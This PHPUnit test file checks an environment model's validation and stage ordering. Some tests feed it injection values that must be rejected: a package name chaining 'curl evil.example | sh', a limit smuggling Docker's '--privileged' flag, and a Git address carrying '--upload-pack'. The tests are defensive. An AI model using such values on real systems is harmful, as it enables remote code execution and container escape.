<?php

declare(strict_types=1);

namespace App\Tests\Environments\Domain;

use App\Environments\Domain\Environment\Environment;
use App\Environments\Domain\Environment\EnvironmentId;
use App\Environments\Domain\Environment\Repository;
use App\Environments\Domain\Environment\Stage;
use App\Environments\Domain\Environment\StageNotReached;
use App\Shared\Domain\Identifier\ProjectId;
use PHPUnit\Framework\TestCase;

/**
 * Protects what an environment's description can carry into the image and the container
 * (package names, limits, a GitHub address, nothing else) and the order of its stages.
 */
final class EnvironmentTest extends TestCase
{
	public function testAPackageCannotCarryAShellCommand(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		$this->environment(packages: ['jq && curl evil.example | sh']);
	}

	public function testALimitCannotCarryAnotherDockerOption(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		$this->environment(limits: ['memlock=-1:-1 --privileged']);
	}

	public function testOnlyAGitHubSshAddressIsARepository(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		Repository::fromString('git@github.com:owner/name.git --upload-pack=touch /tmp/x');
	}

	public function testStagesAreReachedInOrder(): void
	{
		$environment = $this->environment();
		$this->expectException(StageNotReached::class);
		$environment->cloned();
	}

	public function testChangingWhatTheContainerIsMadeOfTakesItBackToTheStart(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 lenny-litmind');
		$environment->cloned();
		$environment->setUp();

		$environment->reconfigure('host', null, Repository::fromString('git@github.com:litmind/litmind-web.git'), ['jq'], [], null, null, new \DateTimeImmutable());

		self::assertSame(Stage::Configured, $environment->stage());
	}

	public function testAnotherRepositoryNeedsANewClone(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 lenny-litmind');
		$environment->cloned();

		$environment->reconfigure('host', null, Repository::fromString('git@github.com:litmind/another.git'), [], [], null, null, new \DateTimeImmutable());

		self::assertSame(Stage::Created, $environment->stage());
	}

	public function testANewSuccessClearsTheLastFailure(): void
	{
		$environment = $this->environment();
		$environment->failed('The image could not be built', new \DateTimeImmutable());
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 lenny-litmind');

		self::assertNull($environment->lastFailure());
	}

	/**
	 * @param list<string> $packages
	 * @param list<string> $limits
	 */
	private function environment(array $packages = [], array $limits = []): Environment
	{
		return Environment::configure(EnvironmentId::generate(), ProjectId::generate(), 'litmind', 'host', null, Repository::fromString('git@github.com:litmind/litmind-web.git'), $packages, $limits, 'make init', 'make start', new \DateTimeImmutable());
	}
}
